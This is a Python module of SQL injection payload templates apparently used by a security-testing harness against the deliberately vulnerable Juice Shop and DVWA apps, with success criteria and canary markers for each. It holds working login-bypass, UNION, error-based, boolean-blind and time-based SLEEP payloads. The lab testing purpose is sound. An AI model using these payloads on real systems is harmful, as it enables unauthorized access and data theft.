"""SQL injection payload templates for Juice Shop and DVWA.

Covers the three techniques this library is required to curate: boolean-based
(including the blind true/false content-oracle variant), UNION-based, and
error-based -- realistic for each app's actual backend:

- Juice Shop (SQLite via Sequelize, confirmed in sandbox/README.md Sec2):
  the login endpoint and the product-search endpoint both build a raw SQL
  string by concatenation rather than a parameterized Sequelize call -- this
  is Juice Shop's own, long-documented, intentional vulnerability (not an
  accident of this project's test setup). SQLite's error-based surface is
  much narrower than MySQL's (no extractvalue/updatexml-style oracle); the
  error-based template here instead fingerprints a distinctive SQLite
  syntax-error message that Juice Shop's own error handler is documented to
  leak (CWE-209), rather than inventing a MySQL-only trick that would not
  work against SQLite.
- DVWA (MySQL/MariaDB, confirmed in sandbox/README.md Sec3): both the
  dedicated ``sqli`` and ``sqli_blind`` modules take a raw ``id`` parameter.
  Low security applies no filtering at all. All DVWA payloads below assume
  low security is the currently-pinned level -- per sandbox/dvwa/docker-compose.fragment.yml
  and sandbox/README.md Sec4, the mitmproxy adapter (a separate, not-yet-built
  component) is responsible for pinning the ``security`` cookie on every
  request; nothing in this module sets that cookie itself.

ASSUMPTION FLAGGED FOR LIVE VERIFICATION: the UNION template against Juice
Shop's product search assumes the ``Products`` table has 9 columns (a count
repeated across multiple public Juice Shop v14-v17 write-ups: id, name,
description, price, deluxePrice, image, createdAt, updatedAt, deletedAt).
This was NOT re-confirmed against the pinned v20.3.0 image in this session
(no live container was started). If the schema has drifted, the agent
runtime should fall back to column-count probing
(``')) UNION SELECT NULL,NULL,...--`` incrementing count until no error)
before trusting this exact template.
"""

from ._shared import (
    CANARY_PLACEHOLDER,
    PayloadTemplate,
    boolean_blind_pattern,
    canary_in_http_response,
    http_response_pattern,
    time_based_blind,
)

_C = CANARY_PLACEHOLDER

PAYLOADS: list[PayloadTemplate] = [
    # ------------------------------------------------------------------
    # Juice Shop
    # ------------------------------------------------------------------
    PayloadTemplate(
        name="juiceshop_login_bypass_boolean_tautology",
        vuln_class="sqli",
        technique="boolean_blind",
        http_method="POST",
        path_pattern="/rest/user/login",
        applicable_targets=["juice-shop"],
        content_type="application/json",
        body_template=(
            '{"email": "\' OR 1=1-- ' + _C + '", "password": "irrelevant"}'
        ),
        success_criteria=http_response_pattern(
            "Login succeeds (200 + an authentication token) despite an "
            "arbitrary/wrong password, proving the injected 'OR 1=1' "
            "boolean tautology controlled the WHERE clause truth value "
            "in Juice Shop's raw-concatenated login query.",
            status_codes=(200,),
            body_substrings_any=("authentication", "token", "bid"),
        ),
        cwe="CWE-89",
        description="Boolean-based authentication-bypass SQLi via the email field.",
        notes=(
            "Classic Juice Shop 'Login Bypass' challenge. The trailing "
            "`-- <canary>` is an inert SQL comment used only for request/log "
            "correlation -- the canary is not itself evidence here, since "
            "nothing is reflected or exfiltrated; the evidence is the "
            "successful auth response. No canary_exfiltrated claim is made."
        ),
    ),
    PayloadTemplate(
        name="juiceshop_login_admin_comment_truncation",
        vuln_class="sqli",
        technique="boolean_blind",
        http_method="POST",
        path_pattern="/rest/user/login",
        applicable_targets=["juice-shop"],
        content_type="application/json",
        body_template=(
            '{"email": "admin@juice-sh.op\'-- ' + _C + '", "password": "irrelevant"}'
        ),
        success_criteria=http_response_pattern(
            "Login succeeds as a specifically-named account (admin) via "
            "comment-truncation of the password check (`--`), distinct "
            "from the generic OR-tautology bypass: this proves the "
            "attacker can target a chosen row, not just any row.",
            status_codes=(200,),
            body_substrings_any=("authentication", "token", "bid"),
        ),
        cwe="CWE-89",
        description="Boolean/comment-truncation SQLi targeting a named account.",
        notes="Same raw-query vulnerability as the tautology variant; canary is an inert trace comment only.",
    ),
    PayloadTemplate(
        name="juiceshop_search_union_canary_sqlite_master",
        vuln_class="sqli",
        technique="union_based",
        http_method="GET",
        path_pattern="/rest/products/search",
        applicable_targets=["juice-shop"],
        query_params_template={
            "q": "')) UNION SELECT '" + _C + "','2','3','4','5','6','7','8','9' FROM sqlite_master-- "
        },
        success_criteria=canary_in_http_response(
            "The canary, injected as a literal UNION-ed column value, is "
            "reflected directly in the /rest/products/search JSON response "
            "body -- proof the injected UNION SELECT executed inside the "
            "real query, not just that the request didn't error."
        ),
        cwe="CWE-89",
        description="UNION-based SQLi against the product search endpoint.",
        notes=(
            "Column count (9) assumed from public v14-v17 write-ups of "
            "Juice Shop's Products table shape -- NOT reconfirmed against "
            "the pinned v20.3.0 image live. If this errors with a column-"
            "count mismatch, the runtime should probe nearby counts (7-10) "
            "before concluding the endpoint is not injectable."
        ),
    ),
    PayloadTemplate(
        name="juiceshop_search_error_based_union_column_mismatch",
        vuln_class="sqli",
        technique="error_based",
        http_method="GET",
        path_pattern="/rest/products/search",
        applicable_targets=["juice-shop"],
        query_params_template={"q": "')) UNION SELECT 1-- " + _C},
        success_criteria=http_response_pattern(
            "A deliberately-wrong UNION column count forces a distinctive "
            "SQLite syntax error ('different number of columns' / "
            "'SQLITE_ERROR'); Juice Shop's own error handler is documented "
            "(CWE-209, the 'Error Handling' challenge) to leak the raw "
            "err.message in the JSON error response, fingerprinting the "
            "injection point without needing to extract any actual data.",
            status_codes=(500,),
            body_substrings_any=("sqlite", "syntax error", "different number of columns"),
        ),
        cwe="CWE-89",
        description="Error-based SQLi confirmation via a forced SQLite UNION column-count mismatch.",
        notes=(
            "SQLite has no extractvalue/updatexml-style data-exfiltrating "
            "error oracle like MySQL's; this template only proves "
            "injection-reachability via a distinctive error fingerprint, "
            "it does not claim to exfiltrate data through the error "
            "itself. Canary is an inert trailing SQL comment for trace "
            "correlation only."
        ),
    ),
    # ------------------------------------------------------------------
    # DVWA
    # ------------------------------------------------------------------
    PayloadTemplate(
        name="dvwa_blind_boolean_true_condition",
        vuln_class="sqli",
        technique="boolean_blind",
        http_method="GET",
        path_pattern="/vulnerabilities/sqli_blind/",
        applicable_targets=["dvwa"],
        query_params_template={"id": "1' AND '1'='1' -- " + _C, "Submit": "Submit"},
        success_criteria=boolean_blind_pattern(
            "TRUE half of the boolean-blind pair: id=1 genuinely exists, "
            "and the injected '1'='1' tautology must not suppress that "
            "match, so DVWA's own fixed content-oracle string must appear.",
            expect_present=("exists in the database",),
        ),
        cwe="CWE-89",
        description="Boolean-blind SQLi, TRUE-condition half of the pair.",
        notes=(
            "Pair this with dvwa_blind_boolean_false_control below -- a real "
            "boolean-blind confirmation compares both responses for the "
            "SAME id, not just one. DVWA's low-security blind module "
            "echoes the literal string 'User ID exists in the database.' "
            "on a match, 'User ID is MISSING from the database.' "
            "otherwise -- both strings are DVWA's own, stable across "
            "versions, not this project's invention."
        ),
    ),
    PayloadTemplate(
        name="dvwa_blind_boolean_false_control",
        vuln_class="sqli",
        technique="boolean_blind",
        http_method="GET",
        path_pattern="/vulnerabilities/sqli_blind/",
        applicable_targets=["dvwa"],
        query_params_template={"id": "1' AND '1'='2' -- " + _C, "Submit": "Submit"},
        success_criteria=boolean_blind_pattern(
            "FALSE half of the boolean-blind pair: id=1 still exists, but "
            "the injected '1'='2' condition is false, so the 'exists' "
            "string must now be ABSENT -- corroborating that the TRUE "
            "template's hit above was caused by the injected logic, not "
            "merely by id=1 always matching regardless of the quote.",
            expect_absent=("exists in the database",),
        ),
        cwe="CWE-89",
        description="Boolean-blind SQLi, FALSE-condition negative control.",
        notes="Run alongside dvwa_blind_boolean_true_condition; see that template's notes.",
    ),
    PayloadTemplate(
        name="dvwa_blind_time_based_sleep",
        vuln_class="sqli",
        technique="blind_time_based",
        http_method="GET",
        path_pattern="/vulnerabilities/sqli_blind/",
        applicable_targets=["dvwa"],
        query_params_template={"id": "1' AND SLEEP(5)-- " + _C, "Submit": "Submit"},
        success_criteria=time_based_blind(
            "Response latency crosses a threshold below the injected "
            "SLEEP(5) but comfortably above normal request latency, "
            "confirming the injected SQL actually executed server-side "
            "even with no content difference to observe.",
            min_elapsed_ms=4500.0,
        ),
        cwe="CWE-89",
        description="Time-based blind SQLi via MySQL SLEEP().",
        notes="Only meaningful at low/medium security where the id parameter reaches a real query unmodified.",
    ),
    PayloadTemplate(
        name="dvwa_union_canary_reflection",
        vuln_class="sqli",
        technique="union_based",
        http_method="GET",
        path_pattern="/vulnerabilities/sqli/",
        applicable_targets=["dvwa"],
        query_params_template={
            "id": "' UNION SELECT '" + _C + "','" + _C + "'-- ",
            "Submit": "Submit",
        },
        success_criteria=canary_in_http_response(
            "The canary, injected as both UNION-ed column values (matching "
            "the vulnerable query's 2-column SELECT first_name, last_name "
            "shape), is reflected directly in the page's 'First name:' / "
            "'Surname:' output."
        ),
        cwe="CWE-89",
        description="UNION-based SQLi against the DVWA SQLi module.",
        notes="2-column UNION matches DVWA's documented `SELECT first_name, last_name FROM users WHERE user_id = '$id'` query shape.",
    ),
    PayloadTemplate(
        name="dvwa_error_based_extractvalue_canary",
        vuln_class="sqli",
        technique="error_based",
        http_method="GET",
        path_pattern="/vulnerabilities/sqli/",
        applicable_targets=["dvwa"],
        query_params_template={
            "id": "' AND extractvalue(1,concat(0x7e,'" + _C + "'))-- ",
            "Submit": "Submit",
        },
        success_criteria=canary_in_http_response(
            "The classic MySQL extractvalue()/XPATH error-based oracle: "
            "forcing an invalid XPath expression embeds the canary "
            "directly in the resulting 'XPATH syntax error: ~<canary>' "
            "message, which DVWA's low-security SQLi page is documented "
            "to print verbatim via mysqli_error()."
        ),
        cwe="CWE-89",
        description="Error-based SQLi via MySQL extractvalue(), canary embedded in the forced error message.",
        notes="Depends on PHP/mysqli error display being on, which is DVWA's documented low-security default.",
    ),
]
